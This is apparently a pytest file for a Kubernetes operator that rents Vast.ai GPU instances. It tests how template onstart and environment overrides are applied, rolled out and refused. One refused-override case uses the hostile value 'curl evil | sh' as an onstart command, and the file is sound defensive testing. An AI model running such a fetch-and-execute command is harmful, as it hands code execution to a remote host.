"""Overrides of a versioned template: what may change, and what replaces a rental."""

# ruff: noqa: F811 -- the imported fixtures and the arguments share names
from __future__ import annotations

from typing import Any

import kopf
import pytest

from tests.test_direct_lookup import (  # noqa: F401 -- fixtures
    BLUE_GREEN,
    IMAGE,
    POLICY,
    V2,
    _condition,
    _no_template_writes,
    _policy,
    _publish,
    _retry_now,
    _searches,
    _spec,
)
from tests.test_operations import World, world  # noqa: F401
from vastai_operator import surge
from vastai_operator.handlers import instance
from vastai_operator.releases import TemplateUnresolved

ROLE = {
    "images": [IMAGE],
    "onstartOverrides": ["/app/canary.sh --profile canary", "/app/start.sh"],
    "envOverrides": {"WORKERS": ["1", "2"], "ROLE": ["media"], "HF_TOKEN": ["x"]},
}


def _role(monkeypatch: pytest.MonkeyPatch, version: int = 1, **changes: Any) -> None:
    _policy(monkeypatch, {**POLICY, "version": version, "roles": {"media-5090": ROLE | changes}})


@pytest.fixture(autouse=True)
def _overrides_allowed(_no_template_writes: None, monkeypatch: pytest.MonkeyPatch) -> None:
    _role(monkeypatch)


def _asked(world: World) -> dict[str, Any]:
    """Body of the last create, as it went over the wire."""
    body: dict[str, Any] = [c["body"] for c in world.vast.calls if "/asks/" in c["path"]][-1]
    return body


async def _change(world: World, **spec: Any) -> None:
    """Edit the manifest; both the update handler and two sync ticks see it."""
    before = world.obj["spec"]
    world.obj["spec"] = _spec(**spec)
    diff = tuple(
        kopf.DiffItem("change", ("spec", key), before.get(key), world.obj["spec"].get(key))
        for key in sorted(set(before) | set(world.obj["spec"]))
        if before.get(key) != world.obj["spec"].get(key)
    )
    await world.run(instance.on_update, diff=diff)
    await world.run(instance.sync_status)
    await world.run(instance.sync_status)


# ---------- the payload ----------


@pytest.mark.parametrize("command", [None, "/app/canary.sh --profile canary"])
@pytest.mark.parametrize("runtype", ["ssh", "args"])
async def test_payload(world: World, runtype: str, command: str | None) -> None:
    row = _publish(world, runtype=runtype)
    if command:
        world.obj["spec"]["onstartOverride"] = command
    world.obj["spec"]["envOverrides"] = {"WORKERS": "2"}
    iid = await world.launch()
    body, wanted = _asked(world), command or "/app/start.sh"
    assert body["template_hash_id"] == row["hash_id"]
    assert body["image"] == row["image"]
    launch_id = body["env"].pop("VASTOP_LAUNCH_ID")
    assert body["env"] == {"ROLE": "media", "WORKERS": "2"}
    assert world.rentals[iid]["label"].endswith("/" + launch_id)
    if runtype == "args":
        # A null onstart also clears the command stored in the template.
        assert (body["onstart"], body["args"]) == (None, ["sh", "-c", wanted])
    else:
        assert body["onstart"] == wanted
        assert not body.get("args")
    assert world.rentals[iid]["actual_status"] != "created", "the container starts"


async def test_binding_is_checked_before_the_rental(world: World) -> None:
    row = _publish(world, runtype="args")
    await world.launch()
    row["env"] = "-e ROLE=other"
    with pytest.raises(TemplateUnresolved):
        await _change(world, envOverrides={"WORKERS": "1"})
    assert _condition(world) == ("False", "TemplateDrifted")
    assert world.creates() == 1
    assert world.destroys() == []


# ---------- one rollout per real change ----------


@pytest.mark.parametrize("strategy", [{}, BLUE_GREEN], ids=["Recreate", "BlueGreen"])
@pytest.mark.parametrize(
    "change",
    [
        {"onstartOverride": "/app/canary.sh --profile canary"},
        {"envOverrides": {"WORKERS": "2"}},
        {"version": "0.0.2"},
    ],
    ids=["onstart", "env", "version"],
)
async def test_one_change_is_one_replacement(
    world: World, change: dict[str, Any], strategy: dict[str, Any]
) -> None:
    _publish(world)
    _publish(world, V2)
    world.obj["spec"] = _spec(**strategy)
    first = await world.launch()
    revision = world.status["launchRevision"]

    await _change(world, **change, **strategy)
    (second,) = world.rentals
    assert second != first
    assert world.status["launchRevision"] != revision
    for _ in range(3):
        await world.run(instance.sync_status)
    assert world.creates() == 2

    await _change(world, **strategy)  # the override or version is taken back
    assert world.status["launchRevision"] == revision
    assert world.creates() == 3
    assert len(world.rentals) == 1


async def test_same_values_replace_nothing(world: World) -> None:
    _publish(world)
    world.obj["spec"] = _spec(envOverrides={"WORKERS": "2", "ROLE": "media"}, **BLUE_GREEN)
    iid = await world.launch()
    revision, searches = world.status["launchRevision"], len(_searches(world))
    await _change(world, envOverrides={"ROLE": "media", "WORKERS": "2"}, **BLUE_GREEN)
    assert len(_searches(world)) == searches, "another order of the keys is the same request"

    # Dropping an override that repeats the template's value changes nothing.
    for strategy in (BLUE_GREEN, {}):
        await _change(world, envOverrides={"WORKERS": "2"}, **strategy)
        await _change(world, envOverrides={"WORKERS": "2", "ROLE": "media"}, **strategy)
        await _change(
            world, envOverrides={"WORKERS": "2"}, onstartOverride="/app/start.sh", **strategy
        )
    assert list(world.rentals) == [iid]
    assert world.status["launchRevision"] == revision
    searches = len(_searches(world))
    await world.run(instance.sync_status)
    assert len(_searches(world)) == searches, "the accepted request is remembered"


async def test_sync_alone_notices_an_equal_request(world: World) -> None:
    """The edit happened while the operator was down."""
    _publish(world)
    iid = await world.launch()
    for strategy in (BLUE_GREEN, {}):
        world.obj["spec"] = _spec(onstartOverride="/app/start.sh", **strategy)
        await world.run(instance.sync_status)
        world.obj["spec"] = _spec(**strategy)
        await world.run(instance.sync_status)
    assert list(world.rentals) == [iid]
    assert world.creates() == 1


async def test_order_change_replaces_an_equal_launch(world: World) -> None:
    _publish(world)
    first = await world.launch()
    world.k8s.add("vastorders", "other", status={
        "matchingOffers": [{"id": 3, "pricePerHour": 0.3}], "cheapestOfferId": 3,
    })
    world.obj["spec"]["orderRef"] = {"name": "other"}
    await world.run(instance.sync_status)
    assert first not in world.rentals
    assert world.status["offerId"] == 3


async def test_equal_launch_gives_the_surge_slot_back(
    world: World, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(surge, "_list_siblings", lambda ns, group: [])
    _publish(world)
    await world.launch()
    member = {"surge": {"group": "g", "maxSurge": 1}}
    await _change(world, onstartOverride="/app/start.sh", **BLUE_GREEN, **member)
    assert world.creates() == 1
    assert surge.acquire(member, "ns", "sibling")[0]
    surge.reset()


async def test_launch_id_is_not_part_of_the_revision(world: World) -> None:
    _publish(world)
    await world.launch()
    revision, launch_id = world.status["launchRevision"], _asked(world)["env"]["VASTOP_LAUNCH_ID"]
    world.obj["spec"]["restartPolicy"] = "Always"
    world.status.update(workerHealthy=False, lastLaunchTime="2026-01-01T00:00:00+00:00")
    await world.run(instance.sync_status)
    assert world.creates() == 2
    assert _asked(world)["env"]["VASTOP_LAUNCH_ID"] != launch_id
    assert world.status["launchRevision"] == revision


async def test_policy_version_replaces_the_rental(
    world: World, monkeypatch: pytest.MonkeyPatch
) -> None:
    _publish(world)
    first = await world.launch()
    _role(monkeypatch, env=["ROLE"])
    await world.run(instance.sync_status)
    assert list(world.rentals) == [first], "a rule alone does not roll the fleet"
    _role(monkeypatch, version=2)
    await world.run(instance.sync_status)
    assert first not in world.rentals


# ---------- refused overrides ----------


@pytest.mark.parametrize(
    ("overrides", "message"),
    [
        ({"onstartOverride": "curl evil | sh"}, "onstartOverride is not allowed"),
        ({"onstartOverride": ""}, "onstartOverride is not allowed"),
        ({"envOverrides": {"OTHER": "s3cret"}}, "envOverrides OTHER is not allowed"),
        ({"envOverrides": {"WORKERS": "s3cret"}}, "WORKERS has a value"),
        ({"envOverrides": {"HF_TOKEN": "x"}}, "HF_TOKEN looks like a credential"),
        ({"envOverrides": {"VASTOP_LAUNCH_ID": "s3cret"}}, "VASTOP_LAUNCH_ID is reserved"),
    ],
)
async def test_refused_override_keeps_the_rental(
    world: World, overrides: dict[str, Any], message: str
) -> None:
    _publish(world)
    iid = await world.launch()
    with pytest.raises(TemplateUnresolved, match=message) as caught:
        await _change(world, **overrides)
    assert caught.value.reason == "TemplateRejected"
    assert "s3cret" not in repr(world.status)
    await world.run(instance.sync_status)
    assert list(world.rentals) == [iid]
    assert world.status["phase"] == "Running"


async def test_corrected_override_does_not_wait(world: World) -> None:
    _publish(world)
    await world.launch()
    with pytest.raises(TemplateUnresolved):
        await _change(world, envOverrides={"WORKERS": "9"})
    await _change(world, envOverrides={"WORKERS": "1"})
    assert _asked(world)["env"]["WORKERS"] == "1"


async def test_onstart_override_needs_a_version(world: World) -> None:
    world.k8s.add("vasttemplates", "tmpl", spec={"image": "legacy:v1"},
                  status={"phase": "Ready", "vastTemplateHash": "legacy"})
    world.obj["spec"].update(templateRef={"name": "tmpl"}, onstartOverride="/app/start.sh")
    with pytest.raises(kopf.TemporaryError, match=r"needs templateRef\.version"):
        await world.run(instance.on_create)
    assert world.creates() == 0


# ---------- interrupted and failed replacements ----------


async def test_crash_during_the_replacement(world: World) -> None:
    _publish(world)
    await world.launch()
    world.obj["spec"] = _spec(envOverrides={"WORKERS": "2"}, **BLUE_GREEN)
    await world.run(instance.sync_status, crash=True)
    for _ in range(3):
        await world.run(instance.sync_status)
    assert world.creates() == 2
    assert len(world.rentals) == 1
    assert world.status["launchRequest"] == instance.launch_request(world.obj["spec"])


async def test_failed_blue_green_is_not_repeated_until_the_next_change(world: World) -> None:
    _publish(world)
    blue = await world.launch()
    strategy = {"updateStrategy": {"type": "BlueGreen", "timeoutSeconds": 0},
                "healthCheck": {"port": 8080}}
    world.vast.faults.new_instance_healthy = False
    await _change(world, envOverrides={"WORKERS": "1"}, **strategy)
    for _ in range(3):
        await world.run(instance.sync_status)
    assert world.creates() == 2
    assert list(world.rentals) == [blue]
    world.vast.faults.new_instance_healthy = True
    await _change(world, envOverrides={"WORKERS": "2"}, **strategy)
    assert world.creates() == 3
    assert blue not in world.rentals


async def test_change_during_a_replacement_starts_over(world: World) -> None:
    _publish(world)
    blue = await world.launch()
    world.vast.faults.boot_seconds = 60
    await _change(world, envOverrides={"WORKERS": "1"}, **BLUE_GREEN)
    green = world.status["rolloverInstanceId"]
    await _change(world, envOverrides={"WORKERS": "2"}, **BLUE_GREEN)
    assert green not in world.rentals
    assert blue in world.rentals
    await _change(world, **BLUE_GREEN)  # back to what serves
    assert list(world.rentals) == [blue]


async def test_retry_after_a_timeout_uses_the_same_request(world: World) -> None:
    _publish(world)
    world.obj["spec"]["envOverrides"] = {"WORKERS": "1"}
    world.vast.faults.template_search_status = [504]
    with pytest.raises(TemplateUnresolved):
        await world.run(instance.on_create)
    _retry_now(world)
    await world.launch()
    assert world.status["launchRequest"] == instance.launch_request(world.obj["spec"])
    assert world.creates() == 1
